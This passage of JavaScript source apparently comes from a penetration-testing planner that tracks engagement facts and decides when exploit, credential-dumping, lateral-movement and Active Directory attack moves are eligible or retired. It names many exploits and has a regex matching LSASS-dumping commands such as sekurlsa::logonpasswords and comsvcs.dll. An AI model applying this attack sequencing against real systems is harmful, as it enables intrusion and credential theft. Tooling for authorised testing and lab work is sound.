      } else if (this.id === 'win-interactive-shell' || this.id === 'lateral-exec') {
        if (!someCleanCompleted && this.id === 'win-interactive-shell' && !have['access.desktop']) return false;
        var winFootUsers = Object.create(null), lastWinFootIdx = -1;
        for (var wfi = 0; wfi < seqFacts.length; wfi++) {
          var wff = seqFacts[wfi];
          if (!wff || (wff.state && wff.state !== 'supported')) continue;
          if (wff.kind === 'foothold.windows' || wff.kind === 'access.desktop') {
            lastWinFootIdx = wfi;
            var wfVal = wff.value || {};
            var wfU = String(wfVal.user || wfVal.username || wfVal.identity || '').replace(/^.*[\\/]/, '').split('@')[0].trim().toLowerCase();
            if (wfU) winFootUsers[wfU] = 1;
          }
        }
        for (var wci = lastWinFootIdx + 1; wci < seqFacts.length; wci++) {
          var wcf = seqFacts[wci];
          if (!wcf || (wcf.state && wcf.state !== 'supported')) continue;
          if (wcf.kind === 'credential.available' || wcf.kind === 'credential.plaintext' || wcf.kind === 'credential.password' || wcf.kind === 'hash.ntlm' || wcf.kind === 'winrm.authenticated' || wcf.kind === 'credential.certificate' || wcf.kind === 'kerberos.tickets') {
            var wcVal = wcf.value || {};
            var wcU = String(wcVal.user || wcVal.username || wcVal.principal || '').replace(/^.*[\\/]/, '').split('@')[0].trim().toLowerCase();
            if ((wcU && !/\$$/.test(wcU) && !/^(?:guest|krbtgt|defaultaccount|wdagutilityaccount)$/.test(wcU) && !winFootUsers[wcU]) || (!wcU && (wcf.kind === 'credential.certificate' || wcf.kind === 'kerberos.tickets'))) {
              return false;
            }
          }
        }
      }
    }
    if (allApplicableCompleted) return true;
    if (this.id === 'post-proof-loot-sweep') {
      if (someCleanCompleted || hasCompletedPostProofSweep(facts)) return true;
      return false;
    }
    // Moves whose primary outputs are ONLY generic multi-instance kinds (credential.available,
    // credential.plaintext, credential.candidate, loot.files, config.review) must not settle merely
    // because an unrelated credential/loot fact exists from an earlier step.
    if (this.id === 'recon-ftp' && (have['loot.ssh_key'] || have['credential.ssh_key'])) {
      var ftpFacts = allScoped || (facts.facts || []);
      for (var ffi = 0; ffi < ftpFacts.length; ffi++) {
        var ff = ftpFacts[ffi];
        if (!ff || ff.state !== 'supported') continue;
        var ffv = ff.value || {};
        if ((ff.kind === 'loot.ssh_key' || ff.kind === 'credential.ssh_key') && (ff.source === 'recon-ftp' || /^ftp$/i.test(String(ffv.via || ffv.service || ff.source || '')))) {
          return true;
        }
      }
    }
    if (sMeta.onlyGenericCred || (sMeta.onlyGenericMulti && (facts.context || typeof facts.applicableCommands === 'function' || typeof facts.commandCompleted === 'function'))) {
      if (someCleanCompleted && action.id !== 'keepass-dump-recover') return true;
      var anyGenericHeld = false;
      for (var gi0 = 0; gi0 < pk.length; gi0++) { if (have[pk[gi0]]) { anyGenericHeld = true; break; } }
      if (!anyGenericHeld) return false;
      var rawFactList = allScoped || (facts.facts || []);
      var hasMoveSpecificFact = false;
      for (var rfi = 0; rfi < rawFactList.length; rfi++) {
        var f = rawFactList[rfi];
        if (!f || f.state !== 'supported') continue;
        if (f.source === action.id) { hasMoveSpecificFact = true; break; }
        var v = f.value || {};
        if (v.action_id === action.id || v.via === action.id || v.method === action.id) { hasMoveSpecificFact = true; break; }
        if (action.id === 'password-spray' && /spray/i.test(String(v.method || v.via || ''))) { hasMoveSpecificFact = true; break; }
        if (action.id === 'keepass-dump-recover' && (f.kind === 'credential.available' || f.kind === 'credential.plaintext' || f.kind === 'credential.password') && /keepass/i.test(String(v.method || v.via || v.kind || f.source || ''))) { hasMoveSpecificFact = true; break; }
        if (action.id === 'sccm-exploit' && /sccm/i.test(String(v.method || v.via || v.kind || ''))) { hasMoveSpecificFact = true; break; }
        if (action.id === 'vnc-decrypt' && /vnc/i.test(String(v.method || v.via || v.kind || ''))) { hasMoveSpecificFact = true; break; }
        if (action.id === 'cisco-decrypt' && /cisco/i.test(String(v.method || v.via || v.kind || ''))) { hasMoveSpecificFact = true; break; }
      }
      if (!hasMoveSpecificFact) return false;
    }
    if (this.id === 'windows-custom-binary-triage') {
      var cbtFactPool = allScoped || (facts.facts || []);
      var cbtTgt = (facts && facts.context && facts.context.target) || (facts && facts._resolvedContext && facts._resolvedContext.target) || '';
      for (var cbti = 0; cbti < cbtFactPool.length; cbti++) {
        var cbtf = cbtFactPool[cbti];
        if (!cbtf || cbtf.state !== 'supported') continue;
        var cbtv = cbtf.value || {};
        if (cbtf.source === 'cross-host-reuse' || cbtv.reuseFrom || cbtv.speculativeCrossDomainReuse || cbtv.unvalidatedOnTarget || (cbtv.originHost && cbtTgt && cbtv.originHost !== cbtTgt)) continue;
        if (/^(?:credential\.(?:available|plaintext|password|candidate)|hash\.(?:crackable|candidate))$/.test(cbtf.kind || '')) {
          var isTriageOrigin = cbtf.source === 'windows-custom-binary-triage'
            || /^(?:admintool|binary-triage|binary-strings|shape-assertion|ilspycmd|monodis|ps-binary-scan|cli-probe)$/i.test(String(cbtv.via || cbtv.method || cbtv.kind || ''))
            || /admintool|binary_embedded_password/i.test(String(cbtv.kind || ''));
          if (isTriageOrigin) return true;
        }
      }
    }
    if (this.id === 'recon-web-triage' || this.id === 'whatweb-fingerprint' || this.id === 'check-web-components') {
      if (have['foothold.webshell'] || have['foothold.linux'] || have['foothold.windows'] || have['access.admin'] || have['access.system'] || have['access.root']) return true;
      if (this.id === 'check-web-components' && someCleanCompleted) return true;
      var wtList = allScoped || (facts.facts || []);
      if (!hasNonNmapWebTechFact(facts, allScoped) && wtList.length > 0 && (facts.context || have['scan.nmap.version'] || have['scan.nmap.quick'])) {
        return false;
      }
      if (this.id === 'recon-web-triage' && hasUninspectedHighSignalWebPaths(facts)) {
        return false;
      }
    }
    var allHeld = true;
    for (var i = 0; i < pk.length; i++) { if (!have[pk[i]]) { allHeld = false; break; } }
    if (allHeld) return true;
    // Multi-OS / multi-foothold moves (e.g. produces both foothold.linux and foothold.windows)
    // cannot prove both OS footholds on a single host. Treat an OS-foothold output as satisfied
    // once any full OS foothold (foothold.linux or foothold.windows) is held, a webshell/shell
    // output as satisfied once that shell or a full OS foothold is held, and an admin/system/root
    // output as satisfied once any admin/system/root fact is held.
    var hasOsFoot = !!(have['foothold.linux'] || have['foothold.windows']);
    var hasAdmin = !!(have['access.admin'] || have['access.system'] || have['access.root']);
    var reqHasFoot = sMeta.reqHasFoot;
    var reqHasAdmin = sMeta.reqHasAdmin;
    for (var j = 0; j < pk.length; j++) {
      var k = pk[j];
      if (have[k]) continue;
      if ((k === 'foothold.linux' || k === 'foothold.windows') && hasOsFoot && !reqHasFoot) continue;
      if (k === 'foothold.webshell' && hasOsFoot) continue;
      if (k === 'access.shell' && hasOsFoot && !reqHasFoot) continue;
      var needsDistinctSystem = k === 'access.system' && !have['access.system'] && !have['access.root'] && reqHasFoot && pk.indexOf('access.admin') < 0
        && !!(have['privesc.windows_privilege'] || have['privesc.seimpersonate'] || have['privesc.se_impersonate']);
      if ((k === 'access.admin' || k === 'access.system' || k === 'access.root') && hasAdmin && !reqHasAdmin && !needsDistinctSystem) continue;
      if (this.id === 'file-upload' && k === 'foothold.webshell' && have['web.upload_confirmed']) continue;
      if ((this.id === 'manual-sqli-exploitation' || this.id === 'sqlmap-automation') && (k === 'foothold.webshell' || k === 'credential.candidate') && (have['credential.available'] || have['credential.plaintext'] || (!facts.context && have['db.creds']))) continue;
      if (this.id === 'dump-secrets') {
        var isNonDcDump = !isTargetDomainController(facts);
        var dsTgt = (facts && facts.context && facts.context.target) || (facts && facts._resolvedContext && facts._resolvedContext.target) || '';
        var dsTgtScope = dsTgt ? ('host:' + dsTgt) : '';
        var dsFactList = (facts && Array.isArray(facts.facts)) ? facts.facts : [];
        var hasLsass = hasHostScopedLsassFact(facts, dsTgt);
        if (!hasLsass && facts && facts._resolvedContext && facts._resolvedContext.engagement && Array.isArray(facts._resolvedContext.engagement.activities)) {
          hasLsass = facts._resolvedContext.engagement.activities.some(function (a) {
            return a && (!dsTgt || !a.target || a.target === dsTgt)
              && !(a.outcome && /^(?:environment-error|parser-error|rejected|authorization-denied)$/.test(a.outcome.kind || ''))
              && /-M\s+(?:lsassy|nanodump|procdump|handlekatz)|sekurlsa::logonpasswords|comsvcs\.dll/i.test(String(a.command || a.dispatch || ''));
          });
        }
        var hasSamOrLsa = !!(have['loot.sam'] || have['loot.lsa']);
        var hasHostLsassCreds = !dsTgtScope
          ? !!(have['hash.ntlm'] || have['credential.ntlm_hash'] || have['credential.plaintext'] || have['credential.available'])
          : dsFactList.some(function (f) {
              return f && f.state === 'supported' && f.scope === dsTgtScope
                && /^(?:hash\.ntlm|credential\.(?:ntlm_hash|plaintext|available))$/.test(f.kind || '')
                && !(f.value && f.value.unvalidatedOnTarget);
            });
        var hasLsassCreds = !!(hasLsass && hasHostLsassCreds);
        if (k === 'loot.ntds' && isNonDcDump && ((hasSamOrLsa && (hasLsass || !facts.context)) || hasLsassCreds)) continue;
        if (k === 'credential.candidate' && (have['loot.ntds'] || (hasSamOrLsa && (hasLsass || !facts.context)) || (isNonDcDump && hasLsassCreds))) continue;
      }
      if (this.id === 'capabilities' && k === 'loot.files' && hasAdmin) continue;
      if (this.id === 'suid-gtfobins' && k === 'privesc.leads' && hasAdmin) continue;
      if (this.id === 'suid-gtfobins' && (have['privesc.path_hijack_candidate'] || have['privesc.library_or_script_hijack'] || have['vuln.screen_suid']) && !(facts && facts.values && (facts.values('privesc.suid_candidate') || []).some(function (v) { return v && v.gtfobins_alias; }))) return true;
      if (this.id === 'nmap-fast-open-ports' && (k === 'host.up' || k === 'ports.open') && have['scan.nmap.quick']) {
        var hasZeroPortQuick = !!(facts && Array.isArray(facts.facts) && facts.facts.some(function (f) {
          return f && f.state === 'supported' && f.kind === 'scan.nmap.quick' && f.value && f.value.noOpenPorts === true;
        }));
        var hasActivePivotForScan = !!(have['pivot.active'] || have['tunnel.socks'] || have['tunnel.route'] || have['tunnel.port_forward'] || (have['tunnel.reachable_via_pivot'] && facts && Array.isArray(facts.facts) && facts.facts.some(function (f) {
          return f && f.state === 'supported' && f.kind === 'tunnel.reachable_via_pivot' && f.value && f.value.active === true;
        })));
        if (hasZeroPortQuick && !hasActivePivotForScan) continue;
      }
      if (k === 'proof.captured' && ((pk.indexOf('objective.root_flag') >= 0 && have['objective.root_flag']) || (pk.indexOf('objective.local_flag') >= 0 && have['objective.local_flag']))) continue;
      return false;
    }

    return true;
  };

  var STAGE1_FOOTHOLD_RETIRE_IDS = {
    'nmap-vuln-scripts': 1, 'nmap-udp-top': 1, 'nikto-scan': 1,
    'ssh-user-enum': 1, 'online-brute-ssh': 1, 'blind-brute-ssh': 1, 'online-brute-ftp': 1, 'ftp-bounce': 1,
    'vsftpd-backdoor': 1, 'proftpd-modcopy': 1, 'ftp-upload-webshell': 1, 'ftp-webroot-upload-webshell': 1,
    'drupalgeddon2': 1, 'shellshock': 1, 'webmin-rce': 1, 'cacti-cmdinjection': 1, 'ofbiz-deser': 1,
    'check-log4shell': 1, 'check-struts2': 1, 'phpmyadmin-lfi': 1, 'tomcat-deploy': 1,
    'deserialization': 1, 'command-injection': 1, 'file-upload': 1, 'verb-tampering': 1,
    'ajp-ghostcat': 1, 'java-rmi': 1, 'activemq-cve-2023-46604': 1, 'exiftool-cve-2021-22204': 1,
    'php-backdoor-useragent': 1, 'opennetadmin-rce': 1, 'nostromo-rce': 1, 'jackson-databind-rce': 1,
    'web-config-upload-bypass': 1, 'nibbleblog-myimage-upload-rce': 1, 'solr-velocity-template-rce': 1,
    'gitlab-ci-webshell': 1, 'iis6-webdav-scstorage': 1, 'rejetto-hfs-rce': 1, 'coldfusion-scheduled-task-rce': 1,
    'nginx-log-poisoning-lfi': 1, 'myfaces-viewstate-deserialization-rce': 1, 'node-serialize-rce': 1,
    'usermin-auth-rce': 1, 'usermin-rce': 1, 'zabbix-script-rce': 1, 'zabbix-agent-system-run': 1,
    'splunk-app-rce': 1, 'jdwp-debug': 1, 'wifi-mouse-rce': 1, 'mobile-mouse-rce': 1, 'unrealircd-backdoor': 1,
    'smbghost': 1, 'bluekeep': 1, 'elasticsearch-rce': 1, 'redis-rogue-server-rce': 1,
    'h2-database-console-rce': 1, 'gdbserver-remote-execution': 1, 'nfs-to-foothold': 1,
    'telnet-login': 1, 'rservices-login': 1, 'rsync-write-shell': 1, 'tftp-write-shell': 1,
    'http-request-smuggling': 1, 'prototype-pollution': 1, 'mass-assignment': 1,
    'text4shell': 1, 'freeswitch-esl': 1, 'aerospike-udf-rce': 1
  };
  var STAGE1_ADMIN_RETIRE_IDS = {
    'samba-usermap': 1, 'samba-usermap-script-rce': 1, 'pfsense-rrd-rce': 1,
    'vestacp-auth-rce': 1, 'sireprat-iot-exec': 1, 'oracle-tns-odat-rce': 1,
    'http-request-smuggling-auth': 1
  };
  var STAGE2_POST_ROOT_PRESERVE_IDS = {
    'flag-hunt-linux': 1, 'flag-hunt-windows': 1, 'flag-hunt-root-linux': 1, 'flag-hunt-root-windows': 1,
    'dump-secrets': 1, 'lsass-dump-onbox': 1, 'post-proof-loot-sweep': 1, 'dpapi-secrets': 1,
    'stored-credentials': 1, 'windows-old-hives': 1, 'keepass-dump-recover': 1, 'vhd-mount-sam-extract': 1,
    'azuread-connect-dump': 1, 'linux-loot-hunt': 1, 'sqlite-table-extract': 1, 'access-db-export': 1,
    'ole-macro-analysis': 1, 'gpg-private-key-decrypt': 1, 'git-repo-forensics': 1,
    'vnc-decrypt': 1, 'cisco-decrypt': 1, 'gpp-passwords': 1, 'validate-credential': 1,
    'ligolo-tunnel-pivot': 1, 'dns-tunnel': 1,
    'dcsync': 1, 'own-domain-pth': 1, 'bloodhound-collect': 1, 'bloodyad-acl': 1, 'ad-path-manual': 1,
    'ad-acl-abuse': 1, 'adcs-esc': 1, 'cert-authenticate': 1, 'kerberoast': 1, 'asrep-roast': 1,
    'delegation-abuse': 1, 'unconstrained-delegation': 1, 'shadow-credentials': 1,
    'laps-read': 1, 'gmsa-read': 1, 'adidns-abuse': 1, 'wsus-abuse': 1, 'sccm-enum': 1, 'sccm-exploit': 1,
    'trust-enum': 1, 'ad-recycle-bin-enum': 1, 'powerview-enum': 1, 'ad-legacy-enum': 1, 'ad-psdotnet-enum': 1,
    'coerce-auth': 1, 'kerberos-relay': 1, 'printnightmare': 1, 'certifried': 1, 'zerologon': 1
  };

  Action.prototype.obsolete = function (facts, preHave) {
    // True once a later achievement makes this move pointless - e.g. the coercion->relay lane is moot
    // after a completed DCSync (loot.ntds). Retired like a settled move: dropped from the ready list and
    // the blocked list alike, so the coach stops steering you toward a means to an end you already hold.
    var fast = canUseFastHave(facts, preHave);
    var haveK = function (k) {
      return fast ? !!preHave[k] : !!(facts && typeof facts.has === 'function' && facts.has(k));
    };
    if (this.id === 'windows-enum' && facts) {
      var obsEng = facts._resolvedContext && facts._resolvedContext.engagement;
      var isMultiTgt = !!(obsEng && Array.isArray(obsEng.targets) && obsEng.targets.length > 1);
      if (!isMultiTgt && (haveK('access.admin') || haveK('access.system'))) {
        return true;
      }
    }
    if (this.id === 'wildcard-injection' && (haveK('privesc.cron_writable') || haveK('privesc.cron_wildcard'))) {
      return true;
    }
    // Option A (Two-Stage Retirement):
    // Stage 1: Retire pure initial-access blind RCE, webshell, and SSH/FTP brute gambles once OS shell or SSH/WinRM foothold is held.
    if (STAGE1_FOOTHOLD_RETIRE_IDS[this.id]) {
      if (haveK('foothold.linux') || haveK('foothold.windows') || haveK('access.shell') || haveK('ssh.authenticated') || haveK('winrm.authenticated') || haveK('access.root') || haveK('access.system') || haveK('objective.root_flag')) {
        return true;
      }
    }
    if ((this.id === 'shell-listener' || this.id === 'shell-revshell-windows') && (haveK('foothold.linux') || haveK('foothold.windows') || haveK('access.shell') || haveK('objective.root_flag'))) {
      return true;
    }
    if (STAGE1_ADMIN_RETIRE_IDS[this.id] && (haveK('access.admin') || haveK('access.root') || haveK('access.system') || haveK('objective.root_flag'))) {
      return true;
    }
    // Stage 2: Once objective.root_flag is captured on the host, retire remaining pre-foothold recon/web/brute/local-privesc noise,
    // preserving post-root secret harvesting, uncaptured local.txt, active-need pivoting, and AD domain escalation moves.
    if (haveK('objective.root_flag')) {
      var keepPostRoot = !!STAGE2_POST_ROOT_PRESERVE_IDS[this.id]
        || /^crack-/.test(this.id || '')
        || /^pivot-/.test(this.id || '');
      if (!keepPostRoot && (this.id === 'local-windows-interfaces' || this.id === 'local-linux-interfaces') && !haveK('scan.local.interfaces') && !haveK('host.multihomed')) {
        var rEng = facts && facts._resolvedContext && facts._resolvedContext.engagement;
        if (rEng && Array.isArray(rEng.targets) && rEng.targets.length > 1) keepPostRoot = true;
      }
      if (!keepPostRoot) return true;
    }
    var obsList = this.obsoleted_by || [];
    for (var i = 0; i < obsList.length; i++) {
      var obsKey = obsList[i];
      if (obsKey === 'loot.ntds' && !hasLiveNtdsDump(facts, fast ? preHave : null)) {
        if (this.id === 'dnsadmins-abuse' || this.id === 'shadow-credentials' || (facts && typeof facts.values === 'function')) continue;
      }
      if (fast ? preHave[obsKey] : facts.has(obsKey)) return true;
    }
    return false;
  };

  var DEPRIORITIZE_PENALTY = 40;
  var ACTIONABLE_PRIVESC_VULN_RE = /^vuln\.(jdwp|screen_suid|dirtypipe|dirtycow|polkit|baron_samedit|chkrootkit)$/;
  function hasConcretePrivilegedGroup(facts) {
    if (!facts || typeof facts.has !== 'function' || !facts.has('privesc.privileged_group')) return false;
    if (typeof facts.values !== 'function') return true;
    var vals = facts.values('privesc.privileged_group');
    if (!vals || !vals.length) return true;
    return vals.some(function (v) {
      if (!v) return false;
      var gs = Array.isArray(v.groups) ? v.groups : (v.group ? [v.group] : []);
      if (!gs.length) return true;
      return gs.some(function (g) {
        return !/^(?:adm|video)$/i.test(String(g || '').trim());
      });
    });
  }
  function hasConcretePrivescVector(facts) {
    if (!facts || typeof facts.kinds !== 'function') return false;
    var kinds = facts.kinds();
    for (var k in kinds) {
      if (k === 'privesc.privileged_group') {
        if (hasConcretePrivilegedGroup(facts)) return true;
        continue;
      }
      if ((/^privesc\./.test(k) && k !== 'privesc.leads') || ACTIONABLE_PRIVESC_VULN_RE.test(k)) return true;
    }
    return false;
  }
  Action.prototype.effectivePriority = function (facts) {
    // Base priority, minus a penalty once a fact makes this move a side-quest rather than the point - e.g.
    // post-domain-admin persistence / path-mapping / pivots sink below the objective (flag capture) and the
    // cross-box loot once you already hold loot.ntds. The move stays AVAILABLE, just no longer up top.
    var p = this.priority;
    for (var i = 0; i < this.deprioritize_when.length; i++) { if (facts.has(this.deprioritize_when[i])) { p -= DEPRIORITIZE_PENALTY; break; } }
    if ((this.id === 'windows-enum' || this.id === 'linux-enum') && hasConcretePrivescVector(facts)) {
      p -= 25;
    }
    return p;
  };

  // Authored alternatives allow a command to TEST likely privileged material.
  // They grant no access facts and never authorize commands inside an existing
  // session. Resolved views already restrict material to the selected identity.
  function credentialProbeAllowed(action, facts) {
    var rule = action && action.credential_probe;
    if (!rule || !facts || !facts.values) return false;
    if (facts.context && !facts.context.credentialId) return false;
    var hasNtds = !!(facts.has && facts.has('loot.ntds'));
    var users = rule.users || [], methods = rule.methods || [];
    return facts.values('credential.available').some(function (v) {
      if (!v || !(v.password || v.nthash || v.hash)) return false;
      if (v.speculativeCrossDomainReuse) return false;
      if ((v.unvalidatedOnTarget || v.method === 'binary-strings' || v.via === 'binary-strings') && v.method !== 'dcsync' && !hasNtds) return false;
      var user = String(v.user || '').toLowerCase().replace(/^.*[\\/]/, '');
      return users.indexOf(user) >= 0 || methods.indexOf(v.method || '') >= 0;
    });
  }

  var HTTP_SURFACE_PORT_KINDS = ['port:80', 'port:443', 'port:8080', 'port:8443', 'port:8000', 'port:8888'];
  function hasActionReqKind(action, hasFn, reqKind, facts) {
    if (hasFn(reqKind)) return true;
    if (reqKind === 'http.reachable' && action && action.id === 'ftp-webroot-upload-webshell') {
      for (var p = 0; p < HTTP_SURFACE_PORT_KINDS.length; p++) {
        if (hasFn(HTTP_SURFACE_PORT_KINDS[p])) return true;
      }
    }
    if (reqKind === 'kerberos.reachable') {
      if (hasFn('port:88') || hasFn('ad.dc_candidate')) return true;
      if (action && action.id === 'kerberoast' && hasFn('foothold.windows') && (hasFn('ad.domain_known') || hasFn('host.domain'))) return true;
    }
    if (reqKind === 'port:3306' || reqKind === 'service.mysql' || reqKind === 'port:5432' || reqKind === 'service.postgresql') {
      if (facts) {
        var fl = (facts._resolvedContext && Array.isArray(facts._resolvedContext.allScopedFacts))
          ? facts._resolvedContext.allScopedFacts
          : (Array.isArray(facts.facts) ? facts.facts : null);
        var lbp = extractLoopbackDbPorts(fl);
        if (lbp && ((lbp[3306] && (reqKind === 'port:3306' || reqKind === 'service.mysql')) || (lbp[5432] && (reqKind === 'port:5432' || reqKind === 'service.postgresql')))) {
          return true;
        }
      }
    }
    if (reqKind === 'ad.control_paths' && action && action.id === 'dnsadmins-abuse') {
      if (hasFn('privesc.dnsadmins')) return true;
      if (facts && typeof facts.values === 'function' && (facts.values('privesc.privileged_group') || []).some(function (pg) {
        return pg && (/\bdnsadmins\b/i.test(String(pg.group || '')) || (Array.isArray(pg.groups) && pg.groups.some(function (g) { return /\bdnsadmins\b/i.test(String(g)); })));
      })) return true;
    }
    if (reqKind === 'privesc.stored_credentials' && action && action.id === 'stored-credentials' && hasFn('privesc.ps_history')) {
      return true;
    }
    if (reqKind === 'privesc.systemd_timer' && action && action.id === 'systemd-timer-abuse' && (hasFn('privesc.writable_systemd_unit') || hasFn('privesc.writable_service'))) {
      return true;
    }
    return false;
  }

  var CONTEXT_SENSITIVE_KIND_RE = /^(?:access\.(?:admin|system|root)$|credential\.|(?:smb|ldap|winrm|ssh|rdp|mssql)\.authenticated$|blocker\.)/;
  function actionNeedsForActionContext(action, facts, fastHave) {
    if (action.credential_probe) return true;
    if (action.id === 'win-interactive-shell' || action.id === 'ad-user-enum' || action.id === 'linux-user-switch') return true;
    var hasWinrmOrRdp = fastHave
      ? !!(fastHave['winrm.authenticated'] || fastHave['rdp.authenticated'])
      : (facts.has('winrm.authenticated') || facts.has('rdp.authenticated'));
    if (action.os && action.os.length && hasWinrmOrRdp) return true;
    return v2GetActionMeta(action).hasCtxGate;
  }
  function actionBlockedByInvariantGate(action, facts, fastHave, preFam) {
    var meta = v2GetActionMeta(action);
    var hasWinrmOrRdp = fastHave
      ? !!(fastHave['winrm.authenticated'] || fastHave['rdp.authenticated'])
      : (facts.has('winrm.authenticated') || facts.has('rdp.authenticated'));
    if (action.os && action.os.length && facts._resolvedContext && facts._resolvedContext.locus === 'overview' && !hasWinrmOrRdp) {
      var osOk = preFam !== undefined ? osCompatibleWithFamily(facts, preFam, action.os, action) : osCompatible(facts, action.os, action);
      if (!osOk) return true;
    }
    if (action.id === 'validate-web-panel') {
      var wpAllFacts = (facts && facts._resolvedContext && Array.isArray(facts._resolvedContext.allScopedFacts))
        ? facts._resolvedContext.allScopedFacts
        : (Array.isArray(facts && facts.facts) ? facts.facts : []);
      var hasPanelSurf = !!(fastHave
        ? (fastHave['vuln.vestacp'] || fastHave['vuln.usermin'] || fastHave['vuln.webmin'] || fastHave['web.login_form'] || fastHave['port:8083'] || fastHave['port:20000'] || fastHave['port:10000'])
        : (facts.has('vuln.vestacp') || facts.has('vuln.usermin') || facts.has('vuln.webmin') || facts.has('web.login_form') || facts.has('port:8083') || facts.has('port:20000') || facts.has('port:10000')));
      if (!hasPanelSurf) return true;
      var hasPanelSecret = wpAllFacts.some(function (f) {
        return f && f.state === 'supported' && (f.kind === 'credential.available' || f.kind === 'credential.plaintext') && f.value && (f.value.password || f.value.secret);
      }) || (facts.values && facts.values('credential.available').concat(facts.values('credential.plaintext') || []).some(function (v) {
        return v && (v.password || v.secret);
      }));
      if (!hasPanelSecret) return true;
    }
    var hasFactFn = null, i, reqAllCtx = meta.reqAllCtx;
    for (i = 0; i < action.requires_all.length; i++) {
      if (reqAllCtx[i]) continue;
      var rk = action.requires_all[i];
      var hasRk = fastHave ? !!fastHave[rk] : facts.has(rk);
      if (!hasRk) {
        if (!hasFactFn) hasFactFn = fastHave ? function (k) { return !!fastHave[k]; } : function (k) { return facts.has(k); };
        if (hasActionReqKind(action, hasFactFn, rk, facts)) continue;
        return true;
      }
    }
    if (action.requires_any.length && !action.credential_probe) {
      var anyPossible = false, reqAnyCtx = meta.reqAnyCtx;
      for (i = 0; i < action.requires_any.length; i++) {
        if (reqAnyCtx[i]) { anyPossible = true; break; }
        var yk = action.requires_any[i];
        if (fastHave ? fastHave[yk] : facts.has(yk)) { anyPossible = true; break; }
        if (!hasFactFn) hasFactFn = fastHave ? function (k) { return !!fastHave[k]; } : function (k) { return facts.has(k); };
        if (hasActionReqKind(action, hasFactFn, yk, facts)) { anyPossible = true; break; }
      }
      if (!anyPossible) return true;
    }
    if (action && action.id === 'systemd-timer-abuse') {
      var hasConcreteTimerOrUnit = fastHave
        ? !!(fastHave['privesc.systemd_timer'] || fastHave['privesc.writable_systemd_unit'] || fastHave['privesc.writable_service'] || fastHave['privesc.cron_writable'])
        : (facts.has('privesc.systemd_timer') || facts.has('privesc.writable_systemd_unit') || facts.has('privesc.writable_service') || facts.has('privesc.cron_writable'));
      if (!hasConcreteTimerOrUnit) return true;
    }
    if (action && action.id === 'oracle-tns-odat-rce') {
      var hasOracleSurface = fastHave
        ? !!(fastHave['vuln.oracle_tns'] || fastHave['port:1521'] || fastHave['service.oracle'] || fastHave['oracle.reachable'])
        : (facts.has('vuln.oracle_tns') || facts.has('port:1521') || facts.has('service.oracle') || facts.has('oracle.reachable'));
      if (!hasOracleSurface) return true;
    }
    var _dupCrackCache = (typeof WeakMap !== 'undefined') ? new WeakMap() : null;
    function hasCanonicalCrackAction(dupId) {
      if (!root.OBOL || !root.OBOL.packs || typeof root.OBOL.packs.actions !== 'function') return false;
      var acts = root.OBOL.packs.actions();
      if (!acts || !acts.length) return false;
      var cached = _dupCrackCache ? _dupCrackCache.get(acts) : null;
      if (!cached) {
        cached = { tgs: false, asrep: false };
        for (var ai = 0; ai < acts.length; ai++) {
          if (acts[ai] && acts[ai].id === 'crack-tgs') cached.tgs = true;
          else if (acts[ai] && acts[ai].id === 'crack-asrep') cached.asrep = true;
        }
        if (_dupCrackCache) _dupCrackCache.set(acts, cached);
      }
      return dupId === 'crack-tgs' ? cached.tgs : cached.asrep;
    }

    if (action && (action.id === 'crack-kerberoast' || action.id === 'crack-asrep-offline')) {
      var dupCanonGate = action.id === 'crack-kerberoast' ? 'crack-tgs' : 'crack-asrep';
      if (hasCanonicalCrackAction(dupCanonGate)) return true;
    }
    return false;
  }

  Action.prototype.eligible = function (facts, preHave, preFam) {
    var rMemo = getResolvedFactsMemo(facts);
    var sigBase = 0;
    if (rMemo) {
      sigBase = v2GetActionMeta(this).cacheKey;
      var cachedE = rMemo.elig.get(this);
      if (cachedE === sigBase + 2) return true;
      if (cachedE === sigBase + 1) return false;
    }
    var res = this._eligibleImpl(facts, rMemo ? rMemo.have : preHave, rMemo ? rMemo.fam : preFam);
    if (rMemo) rMemo.elig.set(this, sigBase + (res ? 2 : 1));
    return res;
  };

  function hasMatchingLootFile(facts, extRe, extraKinds) {
    if (!facts) return false;
    if (Array.isArray(extraKinds)) {
      for (var ek = 0; ek < extraKinds.length; ek++) {
        if (facts.has && facts.has(extraKinds[ek])) return true;
      }
    }
    if (typeof facts.values !== 'function') return true;
    var vals = (facts.values('loot.files') || [])
      .concat(facts.values('loot.material') || [])
      .concat(facts.values('privesc.backup_files') || []);
    if (!vals.length) return false;
    var paths = [];
    for (var vi = 0; vi < vals.length; vi++) {
      var v = vals[vi];
      if (!v || typeof v !== 'object') continue;
      if (v.path) paths.push(String(v.path));
      if (v.file) paths.push(String(v.file));
      if (v.archive) paths.push(String(v.archive));
      if (v.name) paths.push(String(v.name));
      if (Array.isArray(v.files)) {
        for (var fi = 0; fi < v.files.length; fi++) {
          var item = v.files[fi];
          var p = (item && typeof item === 'object') ? (item.path || item.file || item.name || '') : String(item || '');
          if (p) paths.push(String(p));
        }
      }
    }
    if (!paths.length) {
      for (var ui = 0; ui < vals.length; ui++) {
        var uv = vals[ui];
        if (!uv || typeof uv !== 'object') continue;
        if (Object.keys(uv).length === 0) return true;
        var metaSig = [uv.kind, uv.detail, uv.format, uv.type].filter(Boolean).join(' ');
        if (metaSig && extRe.test(metaSig)) return true;
      }
      return false;
    }
    for (var pi = 0; pi < paths.length; pi++) {
      if (extRe.test(paths[pi])) return true;
    }
    return false;
  }

  var LINUX_SYSTEM_ACCOUNTS_RE = /^(?:root|daemon|bin|sys|sync|games|man|lp|mail|news|uucp|proxy|www-data|backup|list|irc|gnats|nobody|systemd-[a-z0-9_-]+|messagebus|uuidd|dnsmasq|usbmux|rtkit|sshd|tss|tcpdump|avahi|colord|saned|pulse|gdm|lightdm|polkitd|fwupd-refresh|_apt|_rpc|ntp|statd|mysql|mariadb|postgres|postgresql|redis|mongodb|www|apache|nginx|tomcat|ftp|anonymous|guest)$/i;

  function computeLinuxSwitchCandidates(facts) {
    var empty = { users: [], passwords: [], ownedUsers: Object.create(null), ownedPasswordMap: Object.create(null), isSynthetic: false };
    if (!facts) return empty;
    var rawList = (facts._resolvedContext && Array.isArray(facts._resolvedContext.allScopedFacts))
      ? facts._resolvedContext.allScopedFacts
      : (Array.isArray(facts.facts) ? facts.facts : []);
    var tgt = (facts.context && facts.context.target) || (facts._resolvedContext && facts._resolvedContext.target) || '';
    var tgtScope = tgt ? ('host:' + tgt) : '';
    var scoped = [];
    var anyConcreteFh = false, anyConcreteCred = false;
    for (var i = 0; i < rawList.length; i++) {
      var f = rawList[i];
      if (!f || (f.state && f.state !== 'supported')) continue;
